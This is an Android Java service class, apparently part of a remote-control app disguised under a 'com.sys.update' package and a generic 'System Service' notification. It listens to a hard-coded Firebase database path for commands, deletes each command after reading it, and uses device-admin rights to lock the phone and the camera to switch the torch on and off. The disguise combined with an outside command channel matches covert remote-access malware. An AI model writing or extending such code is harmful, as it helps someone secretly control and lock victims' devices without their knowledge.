package com.sys.update;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.hardware.Camera;
import android.os.Build;
import android.os.IBinder;
import com.google.firebase.database.ChildEventListener;
import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.FirebaseDatabase;

public class BgService extends Service {
    private DevicePolicyManager dpm;
    private ComponentName admin;
    private Camera backCam;
    private Camera.Parameters params;

    @Override
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel("sys", "System", NotificationManager.IMPORTANCE_LOW);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
            Notification n = new Notification.Builder(this, "sys")
                    .setContentTitle("System Service")
                    .setContentText("Running")
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .build();
            startForeground(1, n);
        }
        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        admin = new ComponentName(this, AdminService.class);

        FirebaseDatabase.getInstance(
            "https://syid-chat-default-rtdb.asia-southeast1.firebasedatabase.app"
        ).getReference("rc/commands/default").addChildEventListener(new ChildEventListener() {
            public void onChildAdded(DataSnapshot snap, String prev) {
                String type = snap.child("type").getValue(String.class);
                execute(type);
                snap.getRef().removeValue();
            }
            public void onChildChanged(DataSnapshot s, String p) {}
            public void onChildRemoved(DataSnapshot s) {}
            public void onChildMoved(DataSnapshot s, String p) {}
            public void onCancelled(DatabaseError e) {}
        });
    }

    private void execute(String type) {
        if (type == null) return;
        switch (type) {
            case "lock":
                if (dpm.isAdminActive(admin)) dpm.lockNow();
                break;
            case "torch_on":
                startTorch();
                break;
            case "torch_off":
                stopTorch();
                break;
        }
    }

    private void startTorch() {
        try {
            if (backCam == null) {
                backCam = Camera.open(Camera.CameraInfo.CAMERA_FACING_BACK);
                params = backCam.getParameters();
            }
            params.setFlashMode(Camera.Parameters.FLASH_MODE_TORCH);
            backCam.setParameters(params);
            backCam.startPreview();
        } catch (Exception e) { }
    }

    private void stopTorch() {
        try {
            if (backCam != null) {
                params.setFlashMode(Camera.Parameters.FLASH_MODE_OFF);
                backCam.setParameters(params);
                backCam.stopPreview();
                backCam.release();
                backCam = null;
            }
        } catch (Exception e) { }
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
